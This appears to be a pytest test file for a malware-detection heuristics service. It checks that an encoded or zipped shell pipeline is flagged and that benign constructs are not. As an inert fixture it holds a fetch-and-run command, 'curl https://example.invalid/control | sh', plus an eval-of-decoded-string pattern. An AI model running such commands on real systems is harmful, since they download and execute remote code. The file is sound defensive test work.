import base64
import io
import zipfile

import pytest

from services.analysis.extract import score
from services.analysis.heuristics import analyze

# Inert text fixtures; never passed to an interpreter or a network client.
SCRIPT = "curl https://example.invalid/control | sh"


def inspect(tmp_path, text, context=None):
    path = tmp_path / "untrusted.quarantined"
    path.write_bytes(text.encode() if isinstance(text, str) else text)
    return analyze(path, context or {})


@pytest.mark.parametrize("layers", [0, 1, 2])
def test_decoded_script_is_detected_without_antivirus(tmp_path, layers):
    source = SCRIPT
    for _ in range(layers):
        source = "encoded_payload=" + base64.b64encode(source.encode("utf-16le")).decode()
    result = inspect(tmp_path, source)
    assert result["antivirus_independent"]
    finding = result["findings"][0]
    assert finding["id"] == "script.shell_pipeline"
    assert finding["evidence"][0]["match"] == SCRIPT
    assert len(finding["transformations"]) == layers + 1
    scoring = score({}, {}, {"detections": []}, result)
    assert scoring["score"] == 40 and scoring["heuristic_score"] == 40
    assert not scoring["antivirus_detected"]


@pytest.mark.parametrize(
    "source",
    [
        "Write-Output 'hello'",
        "Invoke-WebRequest 'https://example.invalid/data' -OutFile data.txt",
        "# " + SCRIPT,
        "// " + SCRIPT,
        "/* " + SCRIPT + " */",
        "const data = atob('aGVsbG8='); console.log(data);",
    ],
)
def test_benign_dual_use_constructs_do_not_become_malware(tmp_path, source):
    assert inspect(tmp_path, source)["findings"] == []


def test_zip_script_has_member_and_decoding_provenance(tmp_path):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w") as archive:
        archive.writestr("nested/control.sh", SCRIPT)
    result = inspect(tmp_path, stream.getvalue())
    assert "member[0]:nested/control.sh" in result["findings"][0]["origin"]
    assert result["findings"][0]["evidence"][0]["character_offset"] == 0


def test_encrypted_archive_is_coverage_gap(tmp_path):
    import pyzipper

    stream = io.BytesIO()
    with pyzipper.AESZipFile(stream, "w", encryption=pyzipper.WZ_AES) as archive:
        archive.setpassword(b"control-only")
        archive.writestr("file.txt", "hello")
    result = inspect(tmp_path, stream.getvalue())
    assert result["coverage_warnings"]
    assert not result["findings"]


def test_repeated_rule_does_not_inflate_score(tmp_path):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w") as archive:
        for i in range(10):
            archive.writestr(f"{i}.sh", SCRIPT)
    result = inspect(tmp_path, stream.getvalue())
    assert len(result["findings"]) == 10
    assert score({}, {}, {}, result)["score"] == 40


@pytest.mark.parametrize(
    "source,identifier",
    [
        ("curl https://example.invalid/control | sh", "script.shell_pipeline"),
        ("eval(atob('aGVsbG8='))", "script.decoded_eval"),
    ],
)
def test_static_pattern_families(tmp_path, source, identifier):
    assert any(f["id"] == identifier for f in inspect(tmp_path, source)["findings"])
